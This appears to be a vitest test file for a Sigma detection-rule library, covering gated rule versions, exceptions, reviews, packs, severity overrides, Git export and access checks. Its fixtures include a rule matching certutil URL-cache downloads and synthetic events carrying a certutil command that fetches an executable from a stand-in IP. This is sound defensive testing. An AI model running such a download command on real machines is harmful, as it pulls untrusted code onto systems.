/** Detection library: gated versions, exceptions with a preview, Sigma import, detections as code (Git), roles and size caps. Real engine gate. */
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { defaultEngineEntry } from "../src/engine-adapter.ts";
import { ServiceFacade } from "../src/features/facade.ts";
import { addException, lineDiff, removeException } from "../src/features/library/yamlx.ts";
import { makeFeatureApp } from "./features-helpers.ts";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..", "..");
const CORPUS = path.join(ROOT, "data", "corpus");
const RULES = path.join(ROOT, "data", "rules", "sigmahq");
const sha = (s: string) => createHash("sha256").update(s).digest("hex");

const RULE = `title: Library test certutil urlcache split
id: 11111111-2222-4333-8444-555555555555
status: experimental
description: Certutil used to download a file.
author: library test
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    CommandLine|contains|all:
      - certutil
      - urlcache
      - '-split'
  condition: selection
level: medium
`;
const EDITED = RULE.replace("level: medium", "level: high").replace("Certutil used to download a file.", "Certutil used to download a file from the internet.");
const TOO_BROAD = RULE.replace("id: 11111111-2222-4333-8444-555555555555", "id: 22222222-2222-4333-8444-555555555555").replace(/detection:[\s\S]*condition: selection/, "detection:\n  selection:\n    Image|endswith: '.exe'\n  condition: selection");
const UNSUPPORTED = RULE.replace("id: 11111111-2222-4333-8444-555555555555", "id: 33333333-2222-4333-8444-555555555555").replace("CommandLine|contains|all:", "CommandLine|nosuchmodifier:");

const ev = (id: string, host: string) => ({ id, UtcTime: "2026-01-01 00:00:00.000", Image: "C:\\Windows\\System32\\certutil.exe", OriginalFileName: "CertUtil.exe", CommandLine: `certutil.exe -urlcache -split -f http://203.0.113.9/${id}.exe ${id}.exe`, Computer: host, ProcessId: 4242 });

describe("yaml helpers", () => {
  it("diffs exactly and adds and removes an exception", () => {
    const d = lineDiff(RULE, EDITED);
    expect(d.added).toBe(2);
    expect(d.removed).toBe(2);
    expect(d.lines.filter((l) => l.op !== "eq").map((l) => `${l.op}:${l.line}`)).toEqual(["del:description: Certutil used to download a file.", "add:description: Certutil used to download a file from the internet.", "del:level: medium", "add:level: high"]);
    expect(lineDiff(RULE, RULE).identical).toBe(true);
    const withExc = addException(RULE, "abcdef012345", { host_glob: "build-*" });
    expect(withExc).toContain("condition: (selection) and not mth_exc_abcdef012345");
    expect(withExc).toContain("Computer|startswith: 'build-'");
    expect(removeException(withExc, "abcdef012345")).toBe(RULE);
    expect(() => addException(RULE, "abcdef012345", {})).toThrow(/needs a host glob/);
    expect(() => addException(RULE, "abcdef012345", { host_glob: "a*b*c" })).toThrow(/host glob/);
    expect(() => addException(RULE.replace("condition: selection", "condition: 1 of them"), "abcdef012345", { host_glob: "x*" })).toThrow(/of them/);
  });
});

describe("library (real engine gate)", () => {
  type T = Awaited<ReturnType<typeof makeFeatureApp>>;
  let t: T;
  const tmp: string[] = [];
  const alice = () => t.asPerson("alice", "analyst");
  const bob = () => t.asPerson("bob", "analyst");
  const call = async (method: string, url: string, headers: Record<string, string>, body?: unknown) => {
    const r = await t.app.inject({ method: method as "GET", url, headers: { ...headers, ...(body !== undefined ? { "content-type": "application/json" } : {}) }, ...(body !== undefined ? { payload: JSON.stringify(body) } : {}) });
    return { status: r.statusCode, body: r.body ? (JSON.parse(r.body) as any) : null };
  };
  const settled = async (vid: string): Promise<any> => {
    const until = Date.now() + 150_000;
    for (;;) {
      const r = await call("GET", `/v1/library/versions/${vid}`, alice());
      if (r.status === 200 && !["queued", "gating"].includes(r.body.version.status)) return r.body;
      if (Date.now() > until) throw new Error(`version ${vid} did not settle: ${JSON.stringify(r.body)}`);
      await new Promise((x) => setTimeout(x, 400));
    }
  };
  const importOne = async (yaml: string, extra: object = {}) => {
    const r = await call("POST", "/v1/library/import", alice(), { rules: [yaml], ...extra });
    expect(r.status, JSON.stringify(r.body)).toBe(202);
    return r.body as { batch_id: string; results: { status: string; version_id: string | null; rule_id: string | null; reasons: string[] }[] };
  };
  let baseId = "";
  let editedId = "";

  beforeAll(async () => {
    // No skip: the gate, the corpus and the service's own certificate key are all real here. A missing corpus fails the test.
    expect(fs.existsSync(path.join(CORPUS, "benign.holdout.jsonl")), "the lab corpus is required (data/corpus)").toBe(true);
    t = await makeFeatureApp(["library"], {}, { engineEntry: defaultEngineEntry(), source: { kind: "files", corpusDir: CORPUS, rulesDir: RULES } });
  }, 60_000);
  afterAll(async () => { await t?.app.close(); for (const d of tmp) fs.rmSync(d, { recursive: true, force: true }); });

  it("imports a valid Sigma rule through the gate into shadow, and refuses invalid ones with the reason", async () => {
    const good = await importOne(RULE, { note: "test" });
    expect(good.results[0]!.status).toBe("queued");
    const v = await settled(good.results[0]!.version_id!);
    expect(v.version.status, JSON.stringify(v.version.reasons)).toBe("shadow");
    expect(v.version.verdict).toBe("shadow");
    expect(v.version.metrics.holdout_hits).toBe(0);
    expect(v.version.metrics.holdout_events).toBeGreaterThan(1000);
    expect(v.version.checks.length).toBeGreaterThanOrEqual(8);
    baseId = v.version.rule_id;
    // Certified inside the sandboxed worker with the service's own certificate key (no feature process loads a key).
    expect(JSON.parse((t.db.prepare("SELECT c.json FROM certificates c JOIN rules r ON r.certificate_id=c.id WHERE r.id=?").get(baseId) as { json: string }).json).publicKey).toBe(t.svc.publicKey);
    expect(baseId).toBe("mth-" + sha(RULE).slice(0, 12));
    const row = t.db.prepare("SELECT ring FROM rules WHERE id=?").get(baseId) as { ring: string };
    expect(row.ring).toBe("shadow");
    // The same text again is a duplicate, not a second rule.
    expect((await importOne(RULE)).results[0]).toMatchObject({ status: "duplicate", rule_id: baseId });

    // Invalid: no detection block (refused at once), and an unsupported modifier (refused by the engine's parser).
    const none = await importOne("title: nothing\nlogsource:\n  product: windows\n");
    expect(none.results[0]).toMatchObject({ status: "invalid", version_id: expect.any(String) });
    expect(none.results[0]!.reasons[0]).toMatch(/no detection/);
    const bad = await importOne(UNSUPPORTED);
    const bv = await settled(bad.results[0]!.version_id!);
    expect(bv.version.status).toBe("invalid");
    expect(bv.version.reasons.join(" ")).toMatch(/nosuchmodifier|modifier|unsupported/i);
    expect(t.db.prepare("SELECT COUNT(*) c FROM rules").get()).toEqual({ c: 1 });
    expect(t.ledgerKinds(["library.import"]).length).toBe(4);
    // Nothing the library did reached a ring above shadow.
    expect(t.db.prepare("SELECT COUNT(*) c FROM rules WHERE ring<>'shadow'").get()).toEqual({ c: 0 });
  }, 180_000);

  it("an edit is a new version that is gated: a safe edit enters shadow, an over-broad one is rejected with the failing check", async () => {
    const ok = await call("POST", `/v1/library/rules/${baseId}/versions`, alice(), { yaml: EDITED, note: "raise level" });
    expect(ok.status, JSON.stringify(ok.body)).toBe(202);
    expect(ok.body.version_no).toBe(2);
    const v = await settled(ok.body.version_id);
    expect(["shadow", "rejected"]).toContain(v.version.status);
    expect(v.version.status, JSON.stringify(v.version.reasons)).toBe("shadow");
    editedId = v.version.rule_id;
    expect(editedId).toBe("mth-" + sha(EDITED).slice(0, 12));
    expect(v.previous.rule_id).toBe(baseId);
    expect(v.diff.added).toBe(2);
    expect(v.diff.certificate_changes.length).toBeGreaterThanOrEqual(0);
    const chain = await call("GET", `/v1/library/rules/${editedId}/versions`, alice());
    expect(chain.body.versions.map((x: any) => [x.version_no, x.status, x.rule_id])).toEqual([[1, "shadow", baseId], [2, "shadow", editedId]]);
    const diff = await call("GET", `/v1/library/rules/${editedId}/diff`, alice());
    expect(diff.body.from).toBe(chain.body.versions[0].id);
    expect(diff.body.lines.some((l: any) => l.op === "add" && l.line === "level: high")).toBe(true);

    const broad = await call("POST", `/v1/library/rules/${baseId}/versions`, alice(), { yaml: TOO_BROAD });
    const rej = await settled(broad.body.version_id);
    expect(rej.version.status).toBe("rejected");
    expect(rej.version.reasons.join(" ")).toMatch(/negative selection/);
    expect(t.db.prepare("SELECT COUNT(*) c FROM rules WHERE id=?").get("mth-" + sha(TOO_BROAD).slice(0, 12))).toEqual({ c: 0 });
    // A no-change proposal and a repeat are refused.
    expect((await call("POST", `/v1/library/rules/${baseId}/versions`, alice(), { yaml: RULE })).body.error.code).toBe("no_change");
    expect((await call("POST", `/v1/library/rules/${baseId}/versions`, alice(), { yaml: EDITED })).body.error.code).toBe("already_held");
    const kinds = t.ledgerKinds(["library.version_gated"]).map((e) => e.data["status"]);
    expect(kinds).toContain("rejected");
    expect(kinds.filter((x) => x === "shadow").length).toBe(2);
  }, 240_000);

  it("an exception previews what it hides, equals the saved hidden count, and is a gated version", async () => {
    for (const [id, host] of [["e1", "build-01"], ["e2", "build-02"], ["e3", "web-01"]] as const) {
      t.db.prepare("INSERT INTO events (id, received_at, key_id, signature, json, disposition) VALUES (?,?,?,?,?,?)").run(id, new Date().toISOString(), "k", "s", JSON.stringify(ev(id, host)), "self");
    }
    const scope = { host_glob: "build-*" };
    const pv = await call("POST", "/v1/library/exceptions/preview", alice(), { rule_id: editedId, scope });
    expect(pv.status, JSON.stringify(pv.body)).toBe(200);
    expect(pv.body).toMatchObject({ hits_before: 3, hits_after: 1, hidden: 2, complete: true });
    expect([...pv.body.hidden_event_ids].sort()).toEqual(["e1", "e2"]);
    // A preview is required, and only its author may use it.
    expect((await call("POST", "/v1/library/exceptions", alice(), { preview_id: "prv_000000000000", reason: "build hosts" })).body.error.code).toBe("preview_required");
    expect((await call("POST", "/v1/library/exceptions", bob(), { preview_id: pv.body.preview_id, reason: "build hosts" })).body.error.code).toBe("preview_not_yours");
    expect((await call("POST", "/v1/library/exceptions", alice(), { preview_id: pv.body.preview_id, reason: "build hosts", expires_at: new Date(Date.now() + 120 * 86_400_000).toISOString() })).status).toBe(400);
    const made = await call("POST", "/v1/library/exceptions", alice(), { preview_id: pv.body.preview_id, reason: "Build farm runs certutil during image builds" });
    expect(made.status, JSON.stringify(made.body)).toBe(202);
    expect(made.body.hidden_at_preview).toBe(2);
    expect((await call("POST", "/v1/library/exceptions", alice(), { preview_id: pv.body.preview_id, reason: "again" })).body.error.code).toBe("preview_used");
    const v = await settled(made.body.version_id);
    expect(v.version.status, JSON.stringify(v.version.reasons)).toBe("shadow");
    const list = await call("GET", `/v1/library/exceptions?rule_id=${editedId}`, alice());
    expect(list.body.exceptions[0]).toMatchObject({ id: made.body.exception_id, status: "active", applied_in_rule_id: v.version.rule_id, hidden_at_preview: 2 });
    // Post-save: the saved version's text hides exactly the previewed number of the parent's hits.
    const facade = new ServiceFacade(t.svc as never);
    const parent = (t.db.prepare("SELECT yaml FROM rules WHERE id=?").get(editedId) as { yaml: string }).yaml;
    const saved = (t.db.prepare("SELECT yaml FROM rules WHERE id=?").get(v.version.rule_id) as { yaml: string }).yaml;
    expect((await facade.scanSigma(parent)).hits - (await facade.scanSigma(saved)).hits).toBe(2);
    expect(saved).toContain("mth_exc_" + made.body.exception_id.slice(4));
    expect(t.ledgerKinds(["library.exception_created"]).length).toBe(1);
    // The exception is on the rule's chain, with its version.
    const detail = await call("GET", `/v1/library/rules/${editedId}`, alice());
    expect(detail.body.versions.map((x: any) => x.status)).toEqual(["shadow", "shadow", "rejected", "shadow"]);
    expect(detail.body.exceptions.length).toBe(1);
    expect(detail.body.certificate.verified).toBe(true);
    expect(detail.body.links.overlap).toBe(`#/algebra/${editedId}`);
  }, 240_000);

  it("owner, tags, reviews (never your own proposal) and packs are recorded in the ledger", async () => {
    expect((await call("POST", `/v1/library/rules/${baseId}/owner`, alice(), { owner: "alice" })).body.owner).toBe("alice");
    expect((await call("POST", `/v1/library/rules/${baseId}/tags`, alice(), { tags: ["Lolbin", "t1105"] })).body.tags).toEqual(["lolbin", "t1105"]);
    expect((await call("POST", `/v1/library/rules/${baseId}/tags`, alice(), { tags: ["bad tag"] })).status).toBe(400);
    const chain = (await call("GET", `/v1/library/rules/${baseId}/versions`, alice())).body.versions;
    const v2 = chain.find((x: any) => x.version_no === 2);
    expect((await call("POST", `/v1/library/rules/${baseId}/reviews`, alice(), { target: v2.id, verdict: "approve" })).body.error.code).toBe("self_review");
    const rv = await call("POST", `/v1/library/rules/${baseId}/reviews`, bob(), { target: v2.id, verdict: "approve", note: "Looks right." });
    expect(rv.status).toBe(201);
    const revs = (await call("GET", `/v1/library/rules/${baseId}/reviews`, alice())).body;
    expect(revs.review_summary).toMatchObject({ approvals: 1, change_requests: 0 });
    const list = (await call("GET", "/v1/library/rules?tag=lolbin", alice())).body.rules;
    // Tags belong to the whole chain: the edit and the exception version carry them too.
    expect(list.length).toBe(3);
    expect(list.map((r: any) => r.id)).toContain(baseId);
    expect(list[0]).toMatchObject({ owner: "alice", certificate_verified: true });
    expect(list[0].hits_4w).toHaveLength(4);
    const pack = await call("POST", "/v1/library/packs", alice(), { name: "lolbins", rule_ids: [baseId, editedId] });
    expect(pack.status).toBe(201);
    expect(pack.body.rules).toBe(2);
    expect((await call("POST", "/v1/library/packs", alice(), { name: "lolbins", rule_ids: [baseId] })).body.error.code).toBe("pack_exists");
    const en = await call("POST", `/v1/library/packs/${pack.body.id}/enable`, alice());
    expect(en.body.rules.map((r: any) => r.ring)).toEqual(["shadow", "shadow"]);
    expect(t.db.prepare("SELECT COUNT(*) c FROM rules WHERE ring<>'shadow'").get()).toEqual({ c: 0 });
    for (const k of ["library.review", "library.owner_changed", "library.tags_changed", "library.pack_created", "library.pack_enabled"]) expect(t.ledgerKinds([k]).length, k).toBeGreaterThan(0);
    // packId kept for the export test.
    (globalThis as { __pack?: string }).__pack = pack.body.id;
  }, 60_000);

  it("a severity override is an approver's, needs a reason, belongs to one rule id, leaves the rule text and certificate alone, and is a security ledger entry", async () => {
    const boss = () => t.asPerson("boss", "approver");
    const url = (id: string) => `/v1/library/rules/${id}/severity`;
    const before = (await call("GET", `/v1/library/rules/${baseId}`, alice())).body;
    expect(before).toMatchObject({ rule_level: "medium", severity_override: null });
    expect((await call("POST", url(baseId), alice(), { level: "critical", reason: "this tool only runs on domain controllers" })).status).toBe(403);
    expect((await call("POST", url(baseId), boss(), { level: "critical", reason: "short" })).status).toBe(400);
    expect((await call("POST", url(baseId), boss(), { level: "urgent", reason: "this tool only runs on domain controllers" })).status).toBe(400);
    expect((await call("POST", url(baseId), boss(), { level: null, reason: "nothing to clear yet" })).body.error.code).toBe("nothing_to_clear");
    expect((await call("POST", url("mth-000000000000"), boss(), { level: "high", reason: "no such rule here" })).status).toBe(404);
    const set = await call("POST", url(baseId), boss(), { level: "critical", reason: "this tool only runs on domain controllers" });
    expect(set.status, JSON.stringify(set.body)).toBe(200);
    expect(set.body).toMatchObject({ rule_id: baseId, level: "critical", set_by: "boss", set_role: "approver" });
    const after = (await call("GET", `/v1/library/rules/${baseId}`, alice())).body;
    expect(after.severity_override).toMatchObject({ level: "critical", reason: "this tool only runs on domain controllers", set_by: "boss" });
    // The rule text, its hash and its certificate are unchanged.
    expect(after.yaml_sha256).toBe(before.yaml_sha256);
    expect(after.certificate).toMatchObject({ verified: true, body_sha256: before.certificate.body_sha256 });
    // It belongs to this rule id: the edited version is another id and does not inherit it.
    expect((await call("GET", `/v1/library/rules/${editedId}`, alice())).body).toMatchObject({ rule_level: "high", severity_override: null });
    // The typed api the alert queue reads.
    const api = (t.features as unknown as { entries: Map<string, { api: { severityOverride(t: string, id: string): unknown } }> }).entries.get("library")!.api;
    expect(api.severityOverride("default", baseId)).toMatchObject({ level: "critical", set_by: "boss" });
    expect(api.severityOverride("default", editedId)).toBeNull();
    const e = t.ledgerKinds(["library.severity_set"]);
    expect(e).toHaveLength(1);
    expect(e[0]!.data).toMatchObject({ rule_id: baseId, rule_level: "medium", from: null, to: "critical", role: "approver", person: "boss" });
    expect((await call("POST", url(baseId), boss(), { level: null, reason: "the tool runs everywhere now" })).body).toMatchObject({ level: null });
    expect((await call("GET", `/v1/library/rules/${baseId}`, alice())).body.severity_override).toBeNull();
    expect(t.ledgerKinds(["library.severity_set"])).toHaveLength(2);
  }, 60_000);

  it("exports a pack and then the whole library into a temp Git repo, one commit per export, and refuses this project's own repo", async () => {
    const repo = fs.mkdtempSync(path.join(os.tmpdir(), "mith-library-git-"));
    tmp.push(repo);
    execFileSync("git", ["init", "-q", "-b", "main", repo]);
    const admin = t.h("admin");
    const packId = (globalThis as { __pack?: string }).__pack!;
    const r1 = await call("POST", "/v1/library/git/export", admin, { repo_dir: repo, pack_id: packId, message: "export lolbins pack" });
    expect(r1.status, JSON.stringify(r1.body)).toBe(200);
    expect(r1.body.commit).toMatch(/^[0-9a-f]{40}$/);
    const paths = r1.body.files.map((f: any) => f.path);
    for (const id of [baseId, editedId]) for (const d of ["rules", "certificates", "ads"]) expect(paths.some((p: string) => p.startsWith(`${d}/${id}`)), `${d}/${id}`).toBe(true);
    expect(paths).toContain("INDEX.json");
    expect(paths).toContain("pack.json");
    expect(fs.readFileSync(path.join(repo, "rules", `${baseId}.yml`), "utf8")).toBe(RULE);
    const log = () => execFileSync("git", ["-C", repo, "log", "--format=%H %s"], { encoding: "utf8" }).trim().split("\n");
    expect(log()).toEqual([`${r1.body.commit} export lolbins pack`]);
    // Nothing changed: no second commit.
    const r2 = await call("POST", "/v1/library/git/export", admin, { repo_dir: repo, pack_id: packId, message: "again" });
    expect(r2.body).toMatchObject({ unchanged: true, commit: null, head: r1.body.commit });
    expect(log().length).toBe(1);
    // The whole library: one more commit, and the pack file is gone.
    const r3 = await call("POST", "/v1/library/git/export", admin, { repo_dir: repo, message: "full library" });
    expect(r3.body.commit).toMatch(/^[0-9a-f]{40}$/);
    expect(log().length).toBe(2);
    expect(fs.existsSync(path.join(repo, "pack.json"))).toBe(false);
    expect(fs.readdirSync(path.join(repo, "rules")).length).toBe(3);
    const ledger = t.ledgerKinds(["library.git_export"]);
    expect(ledger.length).toBe(3);
    expect(ledger[0]!.data).toMatchObject({ commit: r1.body.commit, files: paths.length });
    expect((await call("GET", "/v1/library/git/status", alice())).body.exports.length).toBe(3);
    // Refusals: this project's own directory, a plain directory, a stray change in the repo, a relative path.
    expect((await call("POST", "/v1/library/git/export", admin, { repo_dir: ROOT })).body.error.code).toBe("own_repository");
    expect((await call("POST", "/v1/library/git/export", admin, { repo_dir: path.join(ROOT, "server") })).body.error.code).toBe("own_repository");
    const plain = fs.mkdtempSync(path.join(os.tmpdir(), "mith-library-plain-"));
    tmp.push(plain);
    expect((await call("POST", "/v1/library/git/export", admin, { repo_dir: plain })).body.error.code).toBe("not_a_repository");
    fs.writeFileSync(path.join(repo, "NOTES.txt"), "mine");
    expect((await call("POST", "/v1/library/git/export", admin, { repo_dir: repo })).body.error.code).toBe("dirty_worktree");
    expect((await call("POST", "/v1/library/git/export", admin, { repo_dir: "relative/dir" })).status).toBe(400);
  }, 120_000);

  it("role checks: viewers read only, git export is admin only, writes need the engineer tag once people are managed", async () => {
    const viewer = t.asPerson("vera", "viewer");
    expect((await call("GET", "/v1/library/rules", viewer)).status).toBe(200);
    for (const [m, u, b] of [["POST", `/v1/library/rules/${baseId}/versions`, { yaml: EDITED }], ["POST", "/v1/library/import", { yaml: RULE }], ["POST", "/v1/library/exceptions/preview", { rule_id: baseId, scope: { host_glob: "x*" } }], ["POST", `/v1/library/rules/${baseId}/owner`, { owner: "x" }], ["POST", "/v1/library/packs", { name: "xx", rule_ids: [baseId] }]] as const) {
      expect((await call(m, u, viewer, b)).status, u).toBe(403);
    }
    expect((await call("POST", "/v1/library/git/export", alice(), { repo_dir: os.tmpdir() })).status).toBe(403);
    // With the identity table present the engineer tag is required (admins pass).
    t.db.exec("CREATE TABLE identity_people (tenant_id TEXT NOT NULL DEFAULT 'default', person TEXT NOT NULL, display TEXT NOT NULL DEFAULT '', role TEXT NOT NULL, tags TEXT NOT NULL DEFAULT '[]', status TEXT NOT NULL DEFAULT 'active', automation INTEGER NOT NULL DEFAULT 0, demo INTEGER NOT NULL DEFAULT 0, created_by TEXT NOT NULL DEFAULT 'x', created_at TEXT NOT NULL DEFAULT 'x', disabled_at TEXT, PRIMARY KEY (tenant_id, person))");
    t.db.prepare("INSERT INTO identity_people (person, role, tags) VALUES (?,?,?)").run("alice", "analyst", '["engineer"]');
    t.db.prepare("INSERT INTO identity_people (person, role, tags) VALUES (?,?,?)").run("bob", "analyst", "[]");
    const own = { owner: "x" };
    expect((await call("POST", `/v1/library/rules/${baseId}/owner`, bob(), own)).body.error.code).toBe("engineer_required");
    expect((await call("POST", `/v1/library/rules/${baseId}/owner`, alice(), own)).status).toBe(200);
    expect((await call("POST", `/v1/library/rules/${baseId}/owner`, t.h("admin"), own)).status).toBe(200);
    expect((await call("GET", "/v1/library/rules", bob())).status).toBe(200);
  }, 60_000);

  it("size caps: an oversize rule, too many import rules, and an oversize imported document are refused", async () => {
    const big = RULE + "# " + "x".repeat(70_000) + "\n";
    const r = await call("POST", `/v1/library/rules/${baseId}/versions`, t.h("admin"), { yaml: big });
    expect(r.status).toBe(413);
    expect(r.body.error.code).toBe("too_large");
    const many = await call("POST", "/v1/library/import", t.h("admin"), { rules: Array.from({ length: 26 }, (_, i) => RULE.replace("Library test", `Rule ${i}`)) });
    expect(many.status).toBe(413);
    expect(many.body.error.code).toBe("too_many");
    const one = await call("POST", "/v1/library/import", t.h("admin"), { rules: [big] });
    expect(one.status).toBe(202);
    expect(one.body.results[0]).toMatchObject({ status: "invalid" });
    expect(one.body.results[0].reasons[0]).toMatch(/larger than/);
    expect((await call("POST", "/v1/library/import", t.h("admin"), { yaml: RULE, rules: [RULE] })).status).toBe(400);
  }, 60_000);
});
